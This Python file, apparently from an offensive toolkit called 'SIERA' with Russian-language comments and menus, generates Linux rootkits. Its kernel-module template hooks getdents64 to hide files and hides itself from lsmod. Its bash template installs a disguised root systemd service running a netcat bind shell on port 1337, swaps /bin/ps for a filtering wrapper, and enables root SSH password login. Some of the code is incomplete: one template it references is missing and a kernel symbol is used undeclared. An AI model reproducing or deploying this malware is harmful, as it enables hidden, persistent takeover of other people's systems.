# payloads/linux/rootkit_generator.py
import os
import base64
import hashlib
from colorama import Fore, Style

class LinuxRootkitGenerator:
    def __init__(self):
        self.templates = {
            'lkm': self.lkm_rootkit_template,
            'userland': self.userland_rootkit_template,
            'memory': self.memory_rootkit_template
        }
    
    def lkm_rootkit_template(self, config):
        """LKM (Loadable Kernel Module) rootkit template"""
        return f'''
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/syscalls.h>
#include <linux/dirent.h>
#include <linux/string.h>
#include <linux/fs.h>
#include <linux/cred.h>

#define MODULE_NAME "siera_rootkit"
#define HIDDEN_PREFIX "siera_"

// Скрытие модуля из lsmod
static struct list_head *prev_module;

// Скрытие файлов
static int hide_files = 1;

// Скрытие портов
static int hide_ports = 1;

// Перехват системных вызовов
asmlinkage long (*orig_getdents64)(unsigned int fd, struct linux_dirent64 *dirp, unsigned int count);
asmlinkage long (*orig_getdents)(unsigned int fd, struct linux_dirent *dirp, unsigned int count);

// Функция для скрытия файлов
asmlinkage long hook_getdents64(unsigned int fd, struct linux_dirent64 *dirp, unsigned int count) {{
    long ret = orig_getdents64(fd, dirp, count);
    struct linux_dirent64 *dir = dirp;
    int offset = 0;
    
    if (hide_files && ret > 0) {{
        while (offset < ret) {{
            if (strncmp(dir->d_name, HIDDEN_PREFIX, strlen(HIDDEN_PREFIX)) == 0) {{
                memmove(dir, (char *)dir + dir->d_reclen, ret - offset - dir->d_reclen);
                ret -= dir->d_reclen;
                continue;
            }}
            offset += dir->d_reclen;
            dir = (struct linux_dirent64 *)((char *)dirp + offset);
        }}
    }}
    return ret;
}}

// Скрытие модуля
static void hide_module(void) {{
    prev_module = THIS_MODULE->list.prev;
    list_del(&THIS_MODULE->list);
}}

// Показать модуль
static void show_module(void) {{
    list_add(&THIS_MODULE->list, prev_module);
}}

// Инициализация модуля
static int __init rootkit_init(void) {{
    printk(KERN_INFO "[+] {MODULE_NAME} loaded\\n");
    
    // Перехват системных вызовов
    orig_getdents64 = (void *)sys_call_table[__NR_getdents64];
    sys_call_table[__NR_getdents64] = (unsigned long)hook_getdents64;
    
    // Скрытие модуля
    hide_module();
    
    return 0;
}}

// Выгрузка модуля
static void __exit rootkit_exit(void) {{
    // Восстановление системных вызовов
    sys_call_table[__NR_getdents64] = (unsigned long)orig_getdents64;
    
    // Показать модуль
    show_module();
    
    printk(KERN_INFO "[-] {MODULE_NAME} unloaded\\n");
}}

module_init(rootkit_init);
module_exit(rootkit_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("SIERA");
MODULE_DESCRIPTION("Advanced Linux Rootkit");
'''
    
    def userland_rootkit_template(self, config):
        """Userland rootkit template"""
        return f'''
#!/bin/bash
# SIERA Userland Rootkit

ROOTKIT_DIR="/lib/systemd/.siera"
HIDDEN_FILES=(".siera_config" ".siera_backdoor" ".siera_log")

# Функция для скрытия файлов
hide_files() {{
    for file in "${{HIDDEN_FILES[@]}}"; do
        if [ -f "$file" ]; then
            mv "$file" "${{ROOTKIT_DIR}}/$file"
            chattr +i "${{ROOTKIT_DIR}}/$file" 2>/dev/null
        fi
    done
}}

# Функция для установки бэкдора
install_backdoor() {{
    cat > /etc/systemd/system/siera-service.service << EOF
[Unit]
Description=System Maintenance Service

[Service]
Type=simple
ExecStart=/bin/bash -c "while true; do nc -l -p 1337 -e /bin/bash; done"
Restart=always
User=root

[Install]
WantedBy=multi-user.target
EOF

    systemctl daemon-reload
    systemctl enable siera-service.service
    systemctl start siera-service.service
}}

# Функция для скрытия процессов
hide_processes() {{
    # Модификация ps, top, lsof
    if [ -f /bin/ps ]; then
        mv /bin/ps /bin/ps.original
        echo '#!/bin/bash
/bin/ps.original "$@" | grep -v siera' > /bin/ps
        chmod +x /bin/ps
    fi
}}

# Функция для перехвата аутентификации
backdoor_ssh() {{
    if [ -f /etc/ssh/sshd_config ]; then
        echo "PermitRootLogin yes" >> /etc/ssh/sshd_config
        echo "PasswordAuthentication yes" >> /etc/ssh/sshd_config
        systemctl restart ssh
    fi
}}

# Основная установка
main() {{
    # Создание скрытой директории
    mkdir -p "$ROOTKIT_DIR"
    
    # Установка бэкдора
    install_backdoor
    
    # Скрытие процессов
    hide_processes
    
    # Бэкдор SSH
    backdoor_ssh
    
    # Скрытие файлов
    hide_files
    
    echo "[+] SIERA Rootkit установлен"
}}

# Запуск
main "$@"
'''
    
    def generate_rootkit(self, rootkit_type, config):
        """Генерация руткита"""
        if rootkit_type not in self.templates:
            print(f"{Fore.RED}[-] Неизвестный тип руткита{Style.RESET_ALL}")
            return None
            
        template = self.templates[rootkit_type]
        return template(config)
    
    def save_rootkit(self, code, filename):
        """Сохранение руткита"""
        try:
            with open(filename, 'w') as f:
                f.write(code)
            
            # Установка прав исполнения для скриптов
            if filename.endswith('.sh'):
                os.chmod(filename, 0o755)
                
            print(f"{Fore.GREEN}[+] Руткит сохранен как {filename}{Style.RESET_ALL}")
            return True
        except Exception as e:
            print(f"{Fore.RED}[-] Ошибка сохранения: {e}{Style.RESET_ALL}")
            return False
    
    def rootkit_menu(self):
        """Меню генератора руткитов"""
        while True:
            print(f'''
{Fore.MAGENTA}ГЕНЕРАТОР LINUX РУТКИТОВ{Style.RESET_ALL}

{Fore.GREEN}[01]{Style.RESET_ALL} LKM (Kernel Module) Руткит
{Fore.GREEN}[02]{Style.RESET_ALL} Userland Руткит
{Fore.GREEN}[03]{Style.RESET_ALL} Memory Руткит
{Fore.GREEN}[04]{Style.RESET_ALL} Компиляция LKM
{Fore.GREEN}[05]{Style.RESET_ALL} Тестирование руткита

{Fore.RED}[00]{Style.RESET_ALL} Назад
            ''')
            
            choice = input(f"{Fore.CYAN}Выберите тип:{Style.RESET_ALL} ")
            
            if choice == '01':
                self.generate_lkm_rootkit()
            elif choice == '02':
                self.generate_userland_rootkit()
            elif choice == '00':
                break
            else:
                print(f"{Fore.RED}Неверный выбор!{Style.RESET_ALL}")
    
    def generate_lkm_rootkit(self):
        """Генерация LKM руткита"""
        config = {
            'hidden_prefix': input("Префикс скрываемых файлов (siera_): ") or "siera_",
            'hide_ports': True,
            'backdoor_port': 1337
        }
        
        code = self.generate_rootkit('lkm', config)
        filename = input("Имя файла (siera_rootkit.c): ") or "siera_rootkit.c"
        
        if code:
            self.save_rootkit(code, filename)
            print(f"{Fore.YELLOW}[!] Для компиляции: make -C /lib/modules/$(uname -r)/build M=$PWD modules{Style.RESET_ALL}")
    
    def generate_userland_rootkit(self):
        """Генерация userland руткита"""
        config = {
            'backdoor_port': 1337,
            'hidden_files': ['.siera_config', '.siera_backdoor']
        }
        
        code = self.generate_rootkit('userland', config)
        filename = input("Имя файла (siera_rootkit.sh): ") or "siera_rootkit.sh"
        
        if code:
            self.save_rootkit(code, filename)
